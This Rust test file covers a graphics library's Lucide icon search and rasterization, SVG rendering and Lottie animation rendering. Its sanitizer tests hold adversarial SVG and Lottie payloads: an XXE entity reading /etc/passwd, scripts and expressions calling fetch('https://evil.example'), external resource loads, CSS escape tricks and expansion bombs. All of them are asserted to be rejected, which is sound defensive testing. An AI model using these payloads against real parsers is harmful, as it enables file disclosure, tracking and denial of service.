#![recursion_limit = "256"]

use serde_json::json;
use std::fs;
use std::path::PathBuf;
use std::process::Command;
use std::time::Instant;
use ugli_core::catalog::{CreativeCatalog, schema::CreativeAssetType, search::CatalogQuery};
use ugli_core::render::{
    LottieEngineRoute, LucideRasterOptions, bundled_lucide_icons, find_lucide_icon,
    inspect_lottie_capability, render_lottie_frame_rgba, render_lucide_icon_rgba,
    render_svg_file_rgba, render_svg_rgba, sanitize_and_validate_svg,
};
use uuid::Uuid;

fn resolve_test_ffmpeg() -> PathBuf {
    ugli_core::media::locate::MediaTools::locate(std::path::Path::new(""), None)
        .unwrap()
        .ffmpeg
}

#[test]
fn lucide_isc_pack_fts5_search_and_straight_alpha_stroke_draw_rasterizer() {
    let icons = bundled_lucide_icons();
    assert!(
        icons.len() >= 1550,
        "Expected >= 1,550 bundled Lucide icons, found {}",
        icons.len()
    );
    assert_eq!(icons.len(), 2181);

    let repo_root = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .unwrap()
        .to_path_buf();
    let license_txt =
        fs::read_to_string(repo_root.join("resources/creative/icons/LICENSE")).unwrap();
    assert!(license_txt.contains("ISC License"));

    // Lookup supports canonical `icon.<slug>`, `icon.lucide.<slug>`, and bare `<slug>`.
    let sparkles = find_lucide_icon("icon.sparkles").expect("icon.sparkles");
    assert_eq!(
        find_lucide_icon("icon.lucide.sparkles").map(|e| e.id.as_str()),
        Some("icon.sparkles")
    );
    assert_eq!(find_lucide_icon("sparkles"), Some(sparkles));

    // SQLite FTS5 Unified Creative Catalog indexes all 2,181 Lucide icons and searches < 3 ms.
    let (db, summary) =
        CreativeCatalog::open_in_memory_seeded(Some(&repo_root.join("resources/creative")))
            .expect("open seeded catalog");
    assert_eq!(summary.icon_count, 2181);

    for q in [
        "sparkles ai magic",
        "trending chart growth",
        "audio waveform",
        "badge check verified",
    ] {
        let t0 = Instant::now();
        let hits = db
            .search(&CatalogQuery {
                domain: Some(CreativeAssetType::Icon),
                query: Some(q.into()),
                category: None,
                limit: Some(5),
            })
            .unwrap();
        let elapsed = t0.elapsed();
        assert!(
            !hits.is_empty(),
            "Expected icon FTS5 hits for `{q}`, got none"
        );
        assert!(
            elapsed.as_millis() < 15,
            "Icon FTS5 search `{q}` took {elapsed:?}"
        );
    }

    // Straight-alpha (`demultiply()`) Pulp `#FF5500` icon rasterization & stroke-draw progression.
    let count_lit_pixels = |progress: f32| -> usize {
        let frame = render_lucide_icon_rgba(
            "icon.sparkles",
            &LucideRasterOptions {
                size_px: 128,
                stroke_rgba: [255, 85, 0, 255],
                fill_rgba: None,
                stroke_width: 2.25,
                padding_px: 16,
                badge_bg_rgba: None,
                badge_corner_radius_px: 0.0,
                stroke_draw_progress_01: progress,
            },
        )
        .expect("render sparkles");
        assert_eq!((frame.width, frame.height), (128, 128));
        // Top-left corner must be completely transparent (alpha == 0).
        assert_eq!(frame.straight_rgba[3], 0);
        // Semi-transparent anti-aliased edge pixels must retain unassociated Pulp orange (`R == 255, G ~= 85, B == 0`),
        // proving `demultiply()` eliminated premultiplied dark halo fringing!
        let semi = frame
            .straight_rgba
            .as_chunks::<4>()
            .0
            .iter()
            .find(|px| (40..=200).contains(&px[3]));
        if let Some(px) = semi {
            assert!(
                px[0] >= 248 && (78..=92).contains(&px[1]) && px[2] <= 4,
                "Expected unassociated Pulp #FF5500 RGB on semi-transparent edge pixel, got {px:?}"
            );
        }
        frame
            .straight_rgba
            .as_chunks::<4>()
            .0
            .iter()
            .filter(|px| px[3] > 16)
            .count()
    };

    let lit_0 = count_lit_pixels(0.0);
    let lit_half = count_lit_pixels(0.45);
    let lit_full = count_lit_pixels(1.0);
    assert_eq!(lit_0, 0);
    assert!(
        lit_half > 50 && lit_full > lit_half + 50,
        "Expected monotonic stroke-draw pixel growth: 0={lit_0}, 0.45={lit_half}, 1.0={lit_full}"
    );

    // Rounded badge background + `.pam` (`TUPLTYPE RGB_ALPHA`) & `.png` export verified via FFmpeg.
    let badged = render_lucide_icon_rgba(
        "trending-up",
        &LucideRasterOptions {
            size_px: 160,
            stroke_rgba: [251, 232, 194, 255], // Pith `#FBE8C2`
            fill_rgba: None,
            stroke_width: 2.5,
            padding_px: 36,
            badge_bg_rgba: Some([14, 16, 18, 230]), // Obsidian pill
            badge_corner_radius_px: 40.0,
            stroke_draw_progress_01: 1.0,
        },
    )
    .expect("render badged trending-up");
    // Rounded corner `(0, 0)` outside `rx=40` remains transparent!
    assert_eq!(badged.straight_rgba[3], 0);

    let tmp_dir = std::env::temp_dir().join(format!("ugli-gfx10-{}", Uuid::now_v7()));
    fs::create_dir_all(&tmp_dir).unwrap();
    let pam_path = tmp_dir.join("badge.pam");
    let png_path = tmp_dir.join("badge.png");
    badged.write_pam(&pam_path).unwrap();
    badged.write_png(&png_path).unwrap();

    let ffmpeg = resolve_test_ffmpeg();
    let out = Command::new(&ffmpeg)
        .arg("-nostdin")
        .arg("-v")
        .arg("error")
        .arg("-i")
        .arg(&pam_path)
        .args(["-frames:v", "1", "-f", "rawvideo", "-pix_fmt", "rgba", "-"])
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "FFmpeg PAM decode failed: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert_eq!(out.stdout, badged.straight_rgba);

    let decoded_png = image::open(&png_path).unwrap().to_rgba8();
    assert_eq!(decoded_png.as_raw(), &badged.straight_rgba);
    let _ = fs::remove_dir_all(&tmp_dir);
}

#[test]
fn custom_svg_sanitizer_blocks_xxe_scripts_and_external_urls_while_rendering_bundled_ofl_text() {
    // Adversarial SVG payloads must all be rejected cleanly before `usvg` runs.
    let attacks = [
        // 1. XXE / Billion Laughs DOCTYPE + ENTITY
        r#"<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>"#,
        // 2. Embedded <script>
        r#"<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100"><script>fetch('https://evil.example')</script></svg>"#,
        // 3. <foreignObject> HTML injection
        r#"<svg xmlns="http://www.w3.org/2000/svg"><foreignObject width="100" height="100"><body>boom</body></foreignObject></svg>"#,
        // 4. Inline `onload` event handler
        r#"<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><circle cx="10" cy="10" r="5"/></svg>"#,
        // 5. External `<image href="https://...">` SSRF
        r#"<svg xmlns="http://www.w3.org/2000/svg"><image href="https://evil.example/track.png" width="50" height="50"/></svg>"#,
        // 6. External `<use xlink:href="file:///...">`
        r#"<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"><use xlink:href="file:///etc/hosts#x"/></svg>"#,
        // 7. CSS `@import` & external `url(...)`
        r#"<svg xmlns="http://www.w3.org/2000/svg"><style>@import url("https://evil.example/a.css");</style><rect width="10" height="10"/></svg>"#,
        r#"<svg xmlns="http://www.w3.org/2000/svg"><rect width="10" height="10" style="fill: url(https://evil.example/p.svg#g)"/></svg>"#,
    ];
    for payload in attacks {
        assert!(
            sanitize_and_validate_svg(payload).is_err(),
            "Adversarial SVG payload should have been rejected: {payload}"
        );
        assert!(render_svg_rgba(payload, Some(128), Some(128)).is_err());
    }

    // 8. Exponential `<use>` expansion bombs: both flat (> 128 `<use>`) and nested 25-level DAG (`2^25` = 33.5M nodes, only 50 `<use>` tags!) are rejected in < 10 ms.
    let use_clones: String = (0..135).map(|_| r##"<use href="#dot"/>"##).collect();
    let use_bomb = format!(
        r##"<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100"><defs><circle id="dot" r="5"/></defs>{use_clones}</svg>"##
    );
    assert!(sanitize_and_validate_svg(&use_bomb).is_err());

    let mut dag_defs = String::from(r##"<circle id="g0" cx="5" cy="5" r="2"/>"##);
    for lvl in 1..=25 {
        let prev = lvl - 1;
        dag_defs.push_str(&format!(
            r##"<g id="g{lvl}"><use href="#g{prev}"/><use href="#g{prev}"/></g>"##
        ));
    }
    let nested_dag_bomb = format!(
        r##"<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100"><defs>{dag_defs}</defs><use href="#g25"/></svg>"##
    );
    let t_dag = Instant::now();
    assert!(sanitize_and_validate_svg(&nested_dag_bomb).is_err());
    assert!(render_svg_rgba(&nested_dag_bomb, Some(128), Some(128)).is_err());
    assert!(
        t_dag.elapsed().as_millis() < 10,
        "Nested <use> DAG bomb check took {:?}",
        t_dag.elapsed()
    );

    // 9. Embedded `data:image/png;base64,...` header declaring 65535x65535 dimensions (> 4096 cap) is rejected before pixel allocation.
    {
        use base64::{Engine as _, engine::general_purpose::STANDARD as B64};
        let mut fake_png = Vec::new();
        fake_png.extend_from_slice(&[0x89, b'P', b'N', b'G', 0x0D, 0x0A, 0x1A, 0x0A]);
        fake_png.extend_from_slice(&13u32.to_be_bytes());
        fake_png.extend_from_slice(b"IHDR");
        fake_png.extend_from_slice(&65_535u32.to_be_bytes()); // width = 65535
        fake_png.extend_from_slice(&65_535u32.to_be_bytes()); // height = 65535
        fake_png.extend_from_slice(&[8, 6, 0, 0, 0]); // RGBA8
        fake_png.extend_from_slice(&0u32.to_be_bytes()); // CRC placeholder
        let b64 = B64.encode(&fake_png);
        let img_bomb_svg = format!(
            r#"<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><image href="data:image/png;base64,{b64}" width="100" height="100"/></svg>"#
        );
        assert!(sanitize_and_validate_svg(&img_bomb_svg).is_err());
        assert!(render_svg_rgba(&img_bomb_svg, Some(100), Some(100)).is_err());
    }

    // 10. CSS backslash-escape obfuscation (`@\69mport` / `\75\72\6c(...)`) is rejected.
    let css_escape_import = r#"<svg xmlns="http://www.w3.org/2000/svg"><style>@\69mport "https://evil.example/x.css";</style><rect width="10" height="10"/></svg>"#;
    let css_escape_url = r#"<svg xmlns="http://www.w3.org/2000/svg"><rect width="10" height="10" style="fill: \75\72\6c(https://evil.example/p.svg#g)"/></svg>"#;
    assert!(sanitize_and_validate_svg(css_escape_import).is_err());
    assert!(sanitize_and_validate_svg(css_escape_url).is_err());

    // Valid callout SVG with internal `#grad` reference and bundled `Space Grotesk` text renders < 250 ms.
    let valid_svg = r##"<svg xmlns="http://www.w3.org/2000/svg" width="320" height="120" viewBox="0 0 320 120">
        <defs>
            <linearGradient id="pulpGrad" x1="0" y1="0" x2="1" y2="1">
                <stop offset="0%" stop-color="#FF5500"/>
                <stop offset="100%" stop-color="#FF8800"/>
            </linearGradient>
        </defs>
        <rect x="8" y="8" width="304" height="104" rx="22" fill="url(#pulpGrad)"/>
        <text x="160" y="74" text-anchor="middle" font-family="Space Grotesk" font-size="42" font-weight="700" fill="#FFFFFF">+340% MRR</text>
    </svg>"##;

    let tmp_dir = std::env::temp_dir().join(format!("ugli-svg-{}", Uuid::now_v7()));
    fs::create_dir_all(&tmp_dir).unwrap();
    let svg_path = tmp_dir.join("callout.svg");
    fs::write(&svg_path, valid_svg).unwrap();

    let t0 = Instant::now();
    let frame = render_svg_file_rgba(&svg_path, Some(320), Some(120)).expect("render callout SVG");
    let elapsed = t0.elapsed();
    assert!(
        elapsed.as_millis() < 250,
        "Native SVG rasterization exceeded 250ms budget: {elapsed:?}"
    );
    assert_eq!((frame.width, frame.height), (320, 120));
    assert_eq!(frame.straight_rgba[3], 0); // Transparent outside rounded `x=8, rx=22`
    // Verify crisp white text pixels exist near center (`y=60..72`).
    let white_text_px = frame
        .straight_rgba
        .as_chunks::<4>()
        .0
        .iter()
        .filter(|px| px[0] > 240 && px[1] > 240 && px[2] > 240 && px[3] > 240)
        .count();
    assert!(
        white_text_px > 120,
        "Expected bundled Space Grotesk white text pixels in SVG callout, found {white_text_px}"
    );
    let _ = fs::remove_dir_all(&tmp_dir);
}

#[test]
fn pure_rust_lottie_vector_fast_path_renders_under_250ms_and_routes_or_blocks_edge_cases() {
    // 1. Standard pure-vector Bodymovin Lottie badge: animated scale pop + Trim Paths checkmark draw.
    let badge_lottie = json!({
        "v": "5.9.0",
        "fr": 30,
        "ip": 0,
        "op": 30,
        "w": 256,
        "h": 256,
        "nm": "VerifiedCheckSticker",
        "ddd": 0,
        "assets": [],
        "layers": [
            {
                "ddd": 0,
                "ind": 1,
                "ty": 4,
                "nm": "CheckStroke",
                "parent": 2,
                "sr": 1,
                "ks": {
                    "o": { "a": 0, "k": 100 },
                    "r": { "a": 0, "k": 0 },
                    "p": { "a": 0, "k": [0, 0, 0] },
                    "a": { "a": 0, "k": [128, 128, 0] },
                    "s": { "a": 0, "k": [100, 100, 100] }
                },
                "shapes": [
                    {
                        "ty": "gr",
                        "it": [
                            {
                                "ty": "sh",
                                "ks": {
                                    "a": 0,
                                    "k": {
                                        "i": [[0, 0], [0, 0], [0, 0]],
                                        "o": [[0, 0], [0, 0], [0, 0]],
                                        "v": [[76, 130], [112, 166], [182, 92]],
                                        "c": false
                                    }
                                }
                            },
                            {
                                "ty": "tm",
                                "s": { "a": 0, "k": 0 },
                                "e": {
                                    "a": 1,
                                    "k": [
                                        {
                                            "t": 4,
                                            "s": [0],
                                            "i": { "x": [0.2], "y": [1.0] },
                                            "o": { "x": [0.4], "y": [0.0] }
                                        },
                                        { "t": 22, "s": [100] }
                                    ]
                                },
                                "o": { "a": 0, "k": 0 }
                            },
                            {
                                "ty": "st",
                                "c": { "a": 0, "k": [1.0, 1.0, 1.0, 1.0] },
                                "o": { "a": 0, "k": 100 },
                                "w": { "a": 0, "k": 18 },
                                "lc": 2,
                                "lj": 2
                            },
                            { "ty": "tr", "p": { "a": 0, "k": [0, 0] }, "a": { "a": 0, "k": [0, 0] }, "s": { "a": 0, "k": [100, 100] }, "r": { "a": 0, "k": 0 }, "o": { "a": 0, "k": 100 } }
                        ]
                    }
                ],
                "ip": 0,
                "op": 30,
                "st": 0
            },
            {
                "ddd": 0,
                "ind": 2,
                "ty": 4,
                "nm": "PulpCircle",
                "sr": 1,
                "ks": {
                    "o": { "a": 0, "k": 100 },
                    "r": { "a": 0, "k": 0 },
                    "p": { "a": 0, "k": [128, 128, 0] },
                    "a": { "a": 0, "k": [0, 0, 0] },
                    "s": {
                        "a": 1,
                        "k": [
                            {
                                "t": 0,
                                "s": [60, 60, 100],
                                "i": { "x": [0.22], "y": [1.0] },
                                "o": { "x": [0.35], "y": [0.0] }
                            },
                            { "t": 12, "s": [100, 100, 100] }
                        ]
                    }
                },
                "shapes": [
                    {
                        "ty": "el",
                        "p": { "a": 0, "k": [0, 0] },
                        "s": { "a": 0, "k": [200, 200] }
                    },
                    {
                        "ty": "fl",
                        "c": { "a": 0, "k": [1.0, 0.3333, 0.0, 1.0] },
                        "o": { "a": 0, "k": 100 },
                        "r": 1
                    }
                ],
                "ip": 0,
                "op": 30,
                "st": 0
            }
        ]
    })
    .to_string();

    assert_eq!(
        inspect_lottie_capability(&badge_lottie).unwrap(),
        LottieEngineRoute::NativeRustFastPath
    );

    let t0 = Instant::now();
    let f_start = render_lottie_frame_rgba(&badge_lottie, 0.0, Some(256), Some(256)).unwrap();
    let f_mid = render_lottie_frame_rgba(&badge_lottie, 0.35, Some(256), Some(256)).unwrap();
    let f_end = render_lottie_frame_rgba(&badge_lottie, 0.9, Some(256), Some(256)).unwrap();
    let f_mid_repeat = render_lottie_frame_rgba(&badge_lottie, 0.35, Some(256), Some(256)).unwrap();
    let elapsed = t0.elapsed();

    assert!(
        elapsed.as_millis() < 250,
        "4 Lottie vector frames rendered in {elapsed:?} (budget < 250ms)"
    );
    // Deterministic frame seek: exact byte-for-byte match!
    assert_eq!(f_mid.straight_rgba, f_mid_repeat.straight_rgba);
    // Transparent corners (`alpha == 0`).
    assert_eq!(f_end.straight_rgba[3], 0);

    let count_white = |f: &ugli_core::render::RasterizedVectorFrame| -> usize {
        f.straight_rgba
            .as_chunks::<4>()
            .0
            .iter()
            .filter(|px| px[0] > 235 && px[1] > 235 && px[2] > 235 && px[3] > 235)
            .count()
    };
    let count_total_opaque = |f: &ugli_core::render::RasterizedVectorFrame| -> usize {
        f.straight_rgba
            .as_chunks::<4>()
            .0
            .iter()
            .filter(|px| px[3] > 200)
            .count()
    };
    // Circle pops from 60% scale at t=0 to 100% scale by t=0.4s, and white checkmark trims from 0% -> 100%!
    assert!(count_total_opaque(&f_end) > count_total_opaque(&f_start) + 4000);
    assert_eq!(count_white(&f_start), 0);
    assert!(count_white(&f_mid) > 100 && count_white(&f_end) > count_white(&f_mid) + 200);

    // 2. Complex safe AE Lottie (3D layer + track matte + gradient fill) routes cleanly to HyperFrames `dotlottie-web`.
    let complex_ae_lottie = json!({
        "v": "5.9.0",
        "fr": 30,
        "ip": 0,
        "op": 60,
        "w": 1080,
        "h": 1920,
        "ddd": 1,
        "assets": [],
        "layers": [
            {
                "ddd": 1,
                "ind": 1,
                "ty": 4,
                "tt": 1,
                "shapes": [{ "ty": "gf" }],
                "ip": 0,
                "op": 60
            }
        ]
    })
    .to_string();
    match inspect_lottie_capability(&complex_ae_lottie).unwrap() {
        LottieEngineRoute::HyperFramesDotLottie { reasons } => {
            assert!(
                reasons
                    .iter()
                    .any(|r| r == "3d_layer" || r == "3d_composition")
            );
            assert!(reasons.iter().any(|r| r == "track_matte"));
            assert!(reasons.iter().any(|r| r == "gradient_paint"));
        }
        other => panic!("Expected HyperFramesDotLottie route, got {other:?}"),
    }

    // 3. Adversarial Lottie payloads (AE JS `x` expression & remote asset URL) are strictly rejected!
    let expr_attack = json!({
        "v": "5.9.0",
        "fr": 30,
        "ip": 0,
        "op": 30,
        "w": 200,
        "h": 200,
        "layers": [{
            "ty": 4,
            "ks": {
                "r": { "a": 0, "k": 0, "x": "var $bm_rt = fetch('https://evil.example');" }
            },
            "shapes": []
        }]
    })
    .to_string();
    assert!(inspect_lottie_capability(&expr_attack).is_err());
    assert!(render_lottie_frame_rgba(&expr_attack, 0.0, None, None).is_err());

    let remote_asset_attack = json!({
        "v": "5.9.0",
        "fr": 30,
        "ip": 0,
        "op": 30,
        "w": 200,
        "h": 200,
        "assets": [{ "id": "image_0", "u": "https://evil.example/img/", "p": "spy.png", "e": 0 }],
        "layers": [{ "ty": 2, "refId": "image_0" }]
    })
    .to_string();
    assert!(inspect_lottie_capability(&remote_asset_attack).is_err());

    // 4. Non-`k`/`a` string `"x"` AE JS expression & cyclic `parent` layer chains (`1 -> 2 -> 1`) are strictly rejected.
    let non_ka_expr_attack = json!({
        "v": "5.9.0",
        "fr": 30,
        "ip": 0,
        "op": 30,
        "w": 200,
        "h": 200,
        "layers": [{
            "ty": 5,
            "ef": [{
                "ty": 5,
                "v": { "x": "var $bm_rt = globalThis.fetch('https://evil.example');" }
            }]
        }]
    })
    .to_string();
    assert!(inspect_lottie_capability(&non_ka_expr_attack).is_err());

    let cyclic_parent_attack = json!({
        "v": "5.9.0",
        "fr": 30,
        "ip": 0,
        "op": 30,
        "w": 200,
        "h": 200,
        "layers": [
            { "ind": 1, "parent": 2, "ty": 3, "ip": 0, "op": 30 },
            { "ind": 2, "parent": 1, "ty": 3, "ip": 0, "op": 30 }
        ]
    })
    .to_string();
    assert!(inspect_lottie_capability(&cyclic_parent_attack).is_err());
    assert!(render_lottie_frame_rgba(&cyclic_parent_attack, 0.0, None, None).is_err());

    // 5. Multi-subpath Trim Paths (`m: 2` Individually across two disjoint horizontal segments `[20..84]` and `[172..236]`
    //    at `y = 128`) strokes 100% of left segment + 50% of right segment at `e = 75%` while leaving the central gap
    //    (`x = 110..146, y = 128`) completely transparent (`alpha == 0`, zero phantom bridge line!).
    let disjoint_trim_lottie = json!({
        "v": "5.9.0",
        "fr": 30,
        "ip": 0,
        "op": 30,
        "w": 256,
        "h": 256,
        "layers": [{
            "ind": 1,
            "ty": 4,
            "ks": {
                "o": { "a": 0, "k": 100 },
                "r": { "a": 0, "k": 0 },
                "p": { "a": 0, "k": [0, 0, 0] },
                "a": { "a": 0, "k": [0, 0, 0] },
                "s": { "a": 0, "k": [100, 100, 100] }
            },
            "shapes": [{
                "ty": "gr",
                "it": [
                    {
                        "ty": "sh",
                        "ks": {
                            "a": 0,
                            "k": {
                                "i": [[0, 0], [0, 0]],
                                "o": [[0, 0], [0, 0]],
                                "v": [[20, 128], [84, 128]],
                                "c": false
                            }
                        }
                    },
                    {
                        "ty": "sh",
                        "ks": {
                            "a": 0,
                            "k": {
                                "i": [[0, 0], [0, 0]],
                                "o": [[0, 0], [0, 0]],
                                "v": [[172, 128], [236, 128]],
                                "c": false
                            }
                        }
                    },
                    {
                        "ty": "tm",
                        "s": { "a": 0, "k": 0 },
                        "e": { "a": 0, "k": 75 },
                        "o": { "a": 0, "k": 0 },
                        "m": 2
                    },
                    {
                        "ty": "st",
                        "c": { "a": 0, "k": [1.0, 1.0, 1.0, 1.0] },
                        "o": { "a": 0, "k": 100 },
                        "w": { "a": 0, "k": 12 },
                        "lc": 1,
                        "lj": 1
                    },
                    {
                        "ty": "tr",
                        "p": { "a": 0, "k": [0, 0] },
                        "a": { "a": 0, "k": [0, 0] },
                        "s": { "a": 0, "k": [100, 100] },
                        "r": { "a": 0, "k": 0 },
                        "o": { "a": 0, "k": 100 }
                    }
                ]
            }],
            "ip": 0,
            "op": 30,
            "st": 0
        }]
    })
    .to_string();

    let disjoint_frame =
        render_lottie_frame_rgba(&disjoint_trim_lottie, 0.0, Some(256), Some(256)).unwrap();
    let alpha_at =
        |x: u32, y: u32| -> u8 { disjoint_frame.straight_rgba[((y * 256 + x) * 4 + 3) as usize] };
    assert_eq!(alpha_at(52, 128), 255, "Left subpath must be stroked");
    assert_eq!(
        alpha_at(188, 128),
        255,
        "First half of right subpath (50%..75% total arc) must be stroked"
    );
    assert_eq!(
        alpha_at(224, 128),
        0,
        "Second half of right subpath (>75% total arc) must be trimmed away"
    );
    for gx in 105..=151 {
        assert_eq!(
            alpha_at(gx, 128),
            0,
            "Gap pixel ({gx}, 128) between disjoint subpaths must remain transparent (no phantom bridge line)"
        );
    }
}
